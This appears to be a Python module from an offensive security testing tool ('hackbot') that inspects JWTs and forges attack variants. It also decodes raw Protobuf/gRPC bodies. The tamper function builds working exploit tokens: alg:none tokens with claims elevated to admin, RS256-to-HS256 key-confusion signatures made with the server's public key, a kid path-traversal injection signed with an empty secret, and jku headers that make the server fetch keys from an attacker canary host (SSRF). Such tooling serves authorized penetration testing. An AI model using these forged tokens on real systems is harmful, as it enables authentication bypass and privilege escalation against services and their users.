"""Offline JWT/JOSE inspection & tampering and schema-free Protobuf/gRPC decoding (0 RPS, implementation.md §3.3).

`hb jwt inspect|tamper` deterministically reads and crafts `alg:none`, RS256->HS256 confusion, `kid` injection,
`jku`/`x5u` SSRF, and claim-tamper variants (pure base64url + HMAC, no network). `hb proto decode` uses
`blackboxprotobuf` to decode gRPC-Web / raw Protobuf bodies without a `.proto` file.
"""

from __future__ import annotations

import base64
import binascii
import gzip
import hashlib
import hmac
import json
from pathlib import Path
from typing import TYPE_CHECKING, Any

if TYPE_CHECKING:  # pragma: no cover
    from hackbot.core.store import HuntStore

_KID_INJECTION = "../../../../dev/null"


def _b64u_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64u_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _encode_segment(obj: Any) -> str:
    return _b64u_encode(json.dumps(obj, separators=(",", ":"), ensure_ascii=True).encode("utf-8"))


def _sign_hs256(signing_input: str, secret: bytes) -> str:
    return _b64u_encode(hmac.new(secret, signing_input.encode("ascii"), hashlib.sha256).digest())


def _split(token: str) -> tuple[dict[str, Any], dict[str, Any], str]:
    parts = token.strip().split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT: expected header.payload[.signature]")
    header = json.loads(_b64u_decode(parts[0]))
    payload = json.loads(_b64u_decode(parts[1]))
    sig = parts[2] if len(parts) >= 3 else ""
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("JWT header/payload are not JSON objects")
    return header, payload, sig


def jwt_inspect(token: str) -> dict[str, Any]:
    try:
        header, payload, sig = _split(token)
    except (ValueError, binascii.Error, json.JSONDecodeError) as exc:
        return {"ok": False, "error": f"cannot parse JWT: {exc}"}
    alg = str(header.get("alg", "")).strip()
    flags: list[str] = []
    if alg.lower() == "none":
        flags.append("ALG_NONE")
    if alg.upper().startswith("HS"):
        flags.append("SYMMETRIC_HS")
    if alg.upper().startswith(("RS", "ES", "PS")):
        flags.append("ASYMMETRIC_CONFUSABLE")
    if "kid" in header:
        flags.append("HAS_KID")
    if "jku" in header:
        flags.append("HAS_JKU")
    if "x5u" in header:
        flags.append("HAS_X5U")
    if not sig:
        flags.append("UNSIGNED")
    return {
        "ok": True,
        "header": header,
        "claims": payload,
        "alg": alg,
        "kid": header.get("kid"),
        "has_signature": bool(sig),
        "flags": flags,
        "attack_surface": _attack_surface(flags),
    }


def _attack_surface(flags: list[str]) -> list[str]:
    hints: list[str] = [
        "test alg:none signature bypass + privilege claim elevation -> hb jwt tamper --mode alg_none --claims-json '{\"role\":\"admin\"}'"
    ]
    if "ASYMMETRIC_CONFUSABLE" in flags:
        hints.append("RS256->HS256 key confusion if server verifies with public key as HMAC secret -> --mode hs256")
    if "HAS_KID" in flags:
        hints.append("kid header may be used in a file/SQL lookup -> --mode kid")
    if "HAS_JKU" in flags or "HAS_X5U" in flags:
        hints.append("jku/x5u may fetch attacker JWKS (SSRF) -> --mode jku with an hb oob canary host")
    return hints


def extract_jwt_from_session(sess: Any) -> str | None:
    """Extract a raw JWT string from a SQLite `sessions` row (`jwt_raw` or `Authorization: Bearer eyJ...`)."""
    if sess is None:
        return None
    raw = str(sess["jwt_raw"] or "").strip() if "jwt_raw" in sess.keys() else ""
    if raw and raw.count(".") >= 2:
        return raw
    try:
        hdrs = json.loads(str(sess["headers_json"] or "{}"))
    except ValueError:
        hdrs = {}
    if isinstance(hdrs, dict):
        for k, v in hdrs.items():
            if str(k).lower() == "authorization":
                val = str(v or "").strip()
                if val.lower().startswith("bearer "):
                    cand = val[7:].strip()
                    if cand.count(".") >= 2:
                        return cand
    return None


def describe_session_auth(sess: Any) -> dict[str, Any]:
    """Return safe, non-secret auth metadata for a `sessions` row (JWT header + claims, NEVER raw signature/secret)."""
    tok = extract_jwt_from_session(sess)
    if not tok:
        return {"auth_kind": "opaque"}
    info = jwt_inspect(tok)
    if not info.get("ok"):
        return {"auth_kind": "opaque"}
    return {
        "auth_kind": "jwt",
        "alg": info.get("alg"),
        "kid": info.get("kid"),
        "claims": info.get("claims"),
        "flags": info.get("flags"),
    }


def jwt_tamper(
    token: str,
    *,
    mode: str = "all",
    claims: dict[str, Any] | None = None,
    pubkey_file: str | None = None,
    jku_url: str | None = None,
) -> dict[str, Any]:
    try:
        header, payload, _sig = _split(token)
    except (ValueError, binascii.Error, json.JSONDecodeError) as exc:
        return {"ok": False, "error": f"cannot parse JWT: {exc}"}

    variants: dict[str, dict[str, Any]] = {}
    warnings: list[str] = []

    def _want(name: str) -> bool:
        return mode == "all" or mode == name

    tampered_claims = dict(payload)
    if claims:
        tampered_claims.update(claims)

    if _want("alg_none"):
        hdr = {**header, "alg": "none"}
        variants["alg_none"] = {"token": f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}.", "note": "alg:none, empty signature"}

    if _want("hs256"):
        if pubkey_file:
            try:
                secret = Path(pubkey_file).read_bytes()
                hdr = {**header, "alg": "HS256"}
                signing_input = f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}"
                variants["hs256"] = {
                    "token": f"{signing_input}.{_sign_hs256(signing_input, secret)}",
                    "note": "RS256->HS256 confusion: HMAC-SHA256 signed with the server's RSA public key (raw PEM bytes)",
                }
                stripped = secret.rstrip(b"\r\n")
                if stripped and stripped != secret:
                    variants["hs256_stripped"] = {
                        "token": f"{signing_input}.{_sign_hs256(signing_input, stripped)}",
                        "note": "RS256->HS256 confusion: HMAC-SHA256 signed with trailing-newline-stripped PEM bytes (matches servers using .strip())",
                    }
            except OSError as exc:
                warnings.append(f"hs256 variant skipped: cannot read pubkey_file: {exc}")
        else:
            warnings.append("hs256 variant needs --pubkey-file <server RSA public key PEM>")

    if _want("kid"):
        hdr = {**header, "kid": _KID_INJECTION, "alg": "HS256"}
        signing_input = f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}"
        variants["kid"] = {
            "token": f"{signing_input}.{_sign_hs256(signing_input, b'')}",
            "note": f"kid set to {_KID_INJECTION!r} (path traversal to an empty-key file); HS256 signed with empty secret",
        }

    if _want("jku"):
        resolved_jku = (jku_url or "").strip()
        if resolved_jku:
            hdr = {**header, "jku": resolved_jku}
            variants["jku"] = {
                "token": f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}.",
                "jku_url": resolved_jku,
                "note": f"jku points at {resolved_jku} (poll hb oob after replay to prove SSRF/JWKS fetch)",
            }
        else:
            warnings.append("jku variant skipped: requires a registered OOB canary URL (run `hb oob new` first, or pass --jku-url)")

    if _want("claim"):
        if claims:
            hdr = {**header, "alg": "none"}
            variants["claim"] = {"token": f"{_encode_segment(hdr)}.{_encode_segment(tampered_claims)}.", "note": "claims merged, alg:none"}
        else:
            warnings.append("claim variant needs --claims-json (e.g. '{\"role\":\"admin\"}')")

    if not variants:
        return {"ok": False, "error": f"no tamper variants produced for mode {mode!r}", "warnings": warnings}
    return {"ok": True, "mode": mode, "variants": variants, "warnings": warnings}


def handle_jwt_op(
    payload: dict[str, Any],
    *,
    store: "HuntStore | None" = None,
    run: dict[str, Any] | None = None,
) -> dict[str, Any]:
    action = str(payload.get("action", "inspect"))
    # The JWT travels under "jwt": the reserved "token" key is the caller's capability token.
    token = str(payload.get("jwt") or "").strip()
    actor = str(payload.get("actor") or "").strip()
    if not token and actor and store is not None and run is not None:
        sess = store.get_session(str(run["target_id"]), actor)
        if sess is None:
            return {"ok": False, "error": f"no stored session for actor {actor!r}"}
        token = extract_jwt_from_session(sess) or ""
        if not token:
            return {
                "ok": False,
                "error": f"session for actor {actor!r} uses cookie/opaque auth and does not carry a JWT; skip hb jwt and test session/CSRF/authz directly",
            }
    if not token:
        return {"ok": False, "error": "jwt requires a token (pass a raw JWT or --actor <actor>)"}
    if action == "inspect":
        return jwt_inspect(token)
    if action == "tamper":
        claims = payload.get("claims")
        if isinstance(claims, str):
            try:
                claims = json.loads(claims)
            except ValueError:
                return {"ok": False, "error": "claims must be valid JSON"}
        jku_url = str(payload.get("jku_url") or payload.get("canary_url") or "").strip() or None
        if not jku_url and store is not None and run is not None:
            probes = store.list_oob_probes(str(run["target_id"]))
            if probes:
                jku_url = f"https://{probes[0]['canary_host']}/jwks.json"
        return jwt_tamper(
            token,
            mode=str(payload.get("mode", "all")),
            claims=claims if isinstance(claims, dict) else None,
            pubkey_file=payload.get("pubkey_file"),
            jku_url=jku_url,
        )
    return {"ok": False, "error": f"unknown jwt action {action!r}; use inspect or tamper"}


def _coerce_proto_bytes(store: "HuntStore | None", run: dict[str, Any] | None, data: str) -> tuple[bytes | None, str | None]:
    raw = (data or "").strip()
    if not raw:
        return None, "proto decode requires data (base64/hex payload, file path, or flow_id)"
    if raw.startswith("flow_") and store is not None and run is not None:
        obs = store.get_observation(raw)
        if obs is None or str(obs["target_id"]) != str(run["target_id"]):
            return None, f"flow {raw!r} not found for this target"
        fpath = Path(str(obs["flow_file_ref"]))
        if fpath.exists():
            with gzip.open(fpath, "rt", encoding="utf-8") as gz:
                flow = json.loads(gz.read())
            body = flow.get("body") or flow.get("request_body") or ""
            return body.encode("latin-1", errors="replace") if isinstance(body, str) else bytes(body or b""), None
        return None, f"flow file for {raw!r} is missing on disk"
    p = Path(raw)
    if len(raw) < 4096 and p.is_file():
        return p.read_bytes(), None
    try:
        return base64.b64decode(raw, validate=True), None
    except (binascii.Error, ValueError):
        pass
    hexed = raw.replace(" ", "").replace("\n", "")
    try:
        return binascii.unhexlify(hexed), None
    except (binascii.Error, ValueError):
        return None, "could not interpret data as base64, hex, a file path, or a flow_id"


def handle_proto_op(store: "HuntStore | None", run: dict[str, Any] | None, payload: dict[str, Any]) -> dict[str, Any]:
    action = str(payload.get("action", "decode"))
    if action != "decode":
        return {"ok": False, "error": f"unknown proto action {action!r}; use decode"}
    raw_bytes, err = _coerce_proto_bytes(store, run, str(payload.get("data", "")))
    if err:
        return {"ok": False, "error": err}
    try:
        import blackboxprotobuf
    except ImportError:
        return {"ok": False, "error": "blackboxprotobuf is not installed in the gateway .venv"}
    # gRPC-Web frames carry a 5-byte length prefix (1 compression flag byte + 4 big-endian length).
    candidates = [raw_bytes]
    if raw_bytes and len(raw_bytes) > 5 and raw_bytes[0] in (0, 1):
        candidates.append(raw_bytes[5:])
    last_err: str | None = None
    for candidate in candidates:
        try:
            message, typedef = blackboxprotobuf.decode_message(candidate)
            return {
                "ok": True,
                "decoded": json.loads(json.dumps(message, default=lambda b: b.hex() if isinstance(b, (bytes, bytearray)) else str(b))),
                "typedef": typedef,
                "grpc_web_framed": candidate is not raw_bytes,
            }
        except Exception as exc:  # blackboxprotobuf raises bare Exceptions on malformed wire data
            last_err = str(exc)
    return {"ok": False, "error": f"protobuf decode failed: {last_err}"}
